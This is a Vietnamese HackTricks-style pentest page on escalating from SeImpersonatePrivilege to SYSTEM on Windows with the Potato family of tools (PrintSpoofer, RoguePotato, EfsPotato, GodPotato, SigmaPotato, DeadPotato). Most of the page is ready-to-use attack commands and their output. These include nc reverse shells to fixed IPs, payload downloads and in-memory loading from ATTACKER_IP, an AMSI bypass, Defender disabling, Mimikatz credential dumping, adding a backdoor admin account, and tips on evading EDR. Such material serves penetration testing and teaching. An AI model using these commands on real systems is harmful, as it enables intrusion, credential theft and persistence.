# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato không hoạt động** trên Windows Server 2019 và Windows 10 build 1809 trở lên. Tuy nhiên, có thể dùng [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) để **tận dụng các đặc quyền tương tự và giành quyền truy cập cấp `NT AUTHORITY\SYSTEM`**. [Bài đăng trên blog này](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) phân tích chuyên sâu công cụ `PrintSpoofer`, có thể dùng để lạm dụng các đặc quyền mạo danh trên máy chủ Windows 10 và Server 2019, nơi JuicyPotato không còn hoạt động.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Một lựa chọn thay thế hiện đại thường xuyên được duy trì trong giai đoạn 2024–2025 là SigmaPotato (một fork của GodPotato), bổ sung khả năng sử dụng phản chiếu trong bộ nhớ/.NET và hỗ trợ mở rộng cho hệ điều hành. Xem cách sử dụng nhanh bên dưới và kho mã trong phần References.

Các trang liên quan để tìm hiểu bối cảnh và các kỹ thuật thủ công:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Yêu cầu và các lỗi thường gặp

Tất cả các kỹ thuật sau đây đều dựa trên việc lạm dụng một dịch vụ đặc quyền có khả năng mạo danh từ một ngữ cảnh có một trong các đặc quyền sau:

- SeImpersonatePrivilege (phổ biến nhất) hoặc SeAssignPrimaryTokenPrivilege
- Không yêu cầu mức toàn vẹn cao nếu token đã có SeImpersonatePrivilege (điển hình với nhiều tài khoản dịch vụ như IIS AppPool, MSSQL, v.v.)

Kiểm tra nhanh các đặc quyền:

```cmd
whoami /priv | findstr /i impersonate
```

Ghi chú vận hành:

- Nếu shell của bạn chạy dưới một token bị hạn chế, không có SeImpersonatePrivilege (thường gặp với Local Service/Network Service trong một số ngữ cảnh), hãy khôi phục các đặc quyền mặc định của tài khoản bằng FullPowers, sau đó chạy một Potato. Ví dụ: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Token của một tiến trình có thể có ít đặc quyền hơn một token khác thuộc cùng tài khoản dịch vụ hoặc phiên đăng nhập. Trong một số cấu hình, một máy khách named pipe trong cùng phiên có thể làm lộ một token khác có SeImpersonatePrivilege, nhưng `RequiredPrivileges` được cấu hình cho dịch vụ và `whoami /priv` mô tả những thứ khác nhau, đồng thời không chứng minh rằng có thể sử dụng token như vậy. Hãy xác minh token thực tế trước khi cân nhắc con đường mạo danh.
- PrintSpoofer cần dịch vụ Print Spooler đang chạy và có thể truy cập qua điểm cuối RPC cục bộ (spoolss). Trong các môi trường được tăng cường bảo mật, nơi Spooler bị vô hiệu hóa sau PrintNightmare, hãy ưu tiên RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato cần một bộ phân giải OXID có thể truy cập qua TCP/135. Nếu lưu lượng egress bị chặn, hãy dùng redirector/port-forwarder (xem ví dụ bên dưới). Kiểm tra các cờ được bản dựng đang sử dụng hỗ trợ.
- EfsPotato/SharpEfsPotato lạm dụng MS-EFSR; nếu một pipe bị chặn, hãy thử các pipe thay thế (lsarpc, efsrpc, samr, lsass, netlogon).
- Lỗi 0x6d3 trong quá trình RpcBindingSetAuthInfo thường cho biết dịch vụ xác thực RPC không xác định/không được hỗ trợ; hãy thử pipe/transport khác hoặc đảm bảo dịch vụ đích đang chạy.
- Các fork kiểu “tất cả trong một” như DeadPotato gộp thêm các mô-đun payload (Mimikatz/SharpHound/Defender off) có ghi vào ổ đĩa; hãy dự kiến mức độ bị EDR phát hiện cao hơn so với các bản gốc tinh gọn.

## <span class="translation-source-anchor" id="quick-demo"></span>Bản demo nhanh

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Ghi chú:
- Bạn có thể dùng -i để khởi chạy một tiến trình tương tác trong console hiện tại, hoặc -c để chạy một lệnh một dòng.
- Yêu cầu dịch vụ Spooler. Nếu dịch vụ này bị tắt, thao tác sẽ thất bại.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

Trong [cách sử dụng ở kho upstream](https://github.com/antonioCoco/RoguePotato#usage), `-e` chỉ định lệnh, `-l` chọn cổng bộ phân giải cục bộ, còn `-c` tùy chọn dùng để chọn một CLSID. Nếu quá trình kích hoạt COM khởi chạy một dịch vụ có đường dẫn tệp thực thi đã bị sửa đổi trước đó, dịch vụ đó có thể thực thi lệnh đã thay đổi mà không cần mạo danh token; hãy kiểm tra cấu hình dịch vụ trước khi cho rằng việc thực thi với quyền SYSTEM quan sát được là do kỹ thuật này.

Nếu cổng 135 đi ra bị chặn, hãy chuyển tiếp bộ phân giải OXID qua socat trên máy chuyển hướng của bạn:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato là một primitive khai thác COM mới hơn, được phát hành vào cuối năm 2022, nhắm vào dịch vụ **PrintNotify** thay vì Spooler/BITS. Tệp nhị phân khởi tạo máy chủ COM PrintNotify, thay thế bằng một `IUnknown` giả, rồi kích hoạt một lệnh gọi lại có đặc quyền thông qua `CreatePointerMoniker`. Khi dịch vụ PrintNotify (chạy với quyền **SYSTEM**) kết nối ngược lại, tiến trình nhân bản token được trả về và khởi chạy payload được cung cấp với đầy đủ đặc quyền.<sup>[[13]](#references)</sup>

Các lưu ý vận hành chính:

* Hoạt động trên Windows 10/11 và Windows Server 2012–2022, miễn là dịch vụ Print Workflow/PrintNotify được cài đặt (dịch vụ này vẫn có mặt ngay cả khi Spooler cũ bị vô hiệu hóa sau PrintNightmare).
* Yêu cầu ngữ cảnh gọi có **SeImpersonatePrivilege** (thường gặp ở IIS APPPOOL, MSSQL và các tài khoản dịch vụ của tác vụ đã lên lịch).
* Chấp nhận lệnh trực tiếp hoặc chế độ tương tác để bạn có thể tiếp tục ở trong bảng điều khiển ban đầu. Ví dụ:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Vì hoàn toàn dựa trên COM, công cụ này không yêu cầu trình lắng nghe named pipe hay bộ chuyển hướng bên ngoài, nên có thể dùng thay thế trực tiếp trên các máy chủ mà Defender chặn việc liên kết RPC của RoguePotato.

Các operator như Ink Dragon chạy PrintNotifyPotato ngay sau khi giành được RCE qua ViewState trên SharePoint để chuyển từ worker `w3wp.exe` sang SYSTEM trước khi cài đặt ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Mẹo: Nếu một pipe không hoạt động hoặc bị EDR chặn, hãy thử các pipe được hỗ trợ khác:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Ghi chú:
- Hoạt động trên Windows 8/8.1–11 và Server 2012–2022 khi có SeImpersonatePrivilege.
- Lấy tệp nhị phân phù hợp với runtime đã cài đặt (ví dụ: `GodPotato-NET4.exe` trên Server 2022 hiện đại).
- Nếu primitive thực thi ban đầu của bạn là webshell/UI có thời gian chờ ngắn, hãy triển khai payload dưới dạng script và yêu cầu GodPotato chạy script đó thay vì chạy một lệnh dài trực tiếp.<sup>[[12]](#references)</sup>

Mẫu triển khai nhanh từ thư mục webroot IIS có quyền ghi:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![image](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato cung cấp hai biến thể nhắm đến các đối tượng DCOM dịch vụ được mặc định đặt thành RPC_C_IMP_LEVEL_IMPERSONATE. Hãy build hoặc sử dụng các tệp nhị phân được cung cấp và chạy lệnh của bạn:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (fork GodPotato đã được cập nhật)

SigmaPotato bổ sung các tính năng tiện ích hiện đại như thực thi trong bộ nhớ thông qua reflection của .NET và một trình hỗ trợ reverse shell bằng PowerShell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Các tính năng bổ sung trong các bản build 2024–2025 (v1.2.x):
- Cờ reverse shell tích hợp `--revshell` và loại bỏ giới hạn 1024 ký tự của PowerShell, nhờ đó bạn có thể chạy các payload vượt qua AMSI dài chỉ trong một lần.
- Cú pháp thân thiện với reflection (`[SigmaPotato]::Main()`), cùng một mẹo né AV sơ đẳng thông qua `VirtualAllocExNuma()` để đánh lạc hướng các heuristic đơn giản.
- `SigmaPotatoCore.exe` riêng, được biên dịch cho .NET 2.0 để dùng trong các môi trường PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (bản làm lại GodPotato năm 2024 với các mô-đun)

DeadPotato giữ nguyên chuỗi mạo danh OXID/DCOM của GodPotato nhưng tích hợp sẵn các công cụ hỗ trợ hậu khai thác, giúp người vận hành có thể chiếm quyền SYSTEM ngay lập tức và thực hiện duy trì quyền truy cập/thu thập mà không cần thêm công cụ nào khác.<sup>[[15]](#references)</sup>

Các mô-đun phổ biến (đều yêu cầu SeImpersonatePrivilege):

- `-cmd "<cmd>"` — chạy lệnh bất kỳ với quyền SYSTEM.
- `-rev <ip:port>` — reverse shell nhanh.
- `-newadmin user:pass` — tạo tài khoản quản trị viên cục bộ để duy trì quyền truy cập.
- `-mimi sam|lsa|all` — thả và chạy Mimikatz để trích xuất thông tin đăng nhập (ghi xuống đĩa, dễ gây chú ý).
- `-sharphound` — chạy SharpHound để thu thập dữ liệu với quyền SYSTEM.
- `-defender off` — tắt tính năng bảo vệ theo thời gian thực của Defender (rất dễ gây chú ý).

Các lệnh một dòng mẫu:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Vì nó đi kèm thêm các tệp nhị phân, hãy dự đoán sẽ có nhiều cảnh báo AV/EDR hơn; hãy dùng GodPotato/SigmaPotato gọn nhẹ hơn khi cần hoạt động bí mật.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [PrintSpoofer – Lạm dụng quyền mạo danh trên Windows 10 và Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [JuicyPotato không còn nữa? Chuyện cũ rồi, chào mừng RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Khôi phục các quyền token mặc định cho tài khoản dịch vụ](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — Rò rỉ NTLM của WMP → NTFS junction trỏ đến webroot để thực thi mã từ xa → FullPowers + GodPotato để lên SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — Macro LibreOffice → webshell IIS → GodPotato để lên SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Bên trong Ink Dragon: Hé lộ mạng lưới chuyển tiếp và cơ chế hoạt động bên trong của một chiến dịch tấn công bí mật](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – Bản làm lại GodPotato với các mô-đun hậu khai thác tích hợp sẵn](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
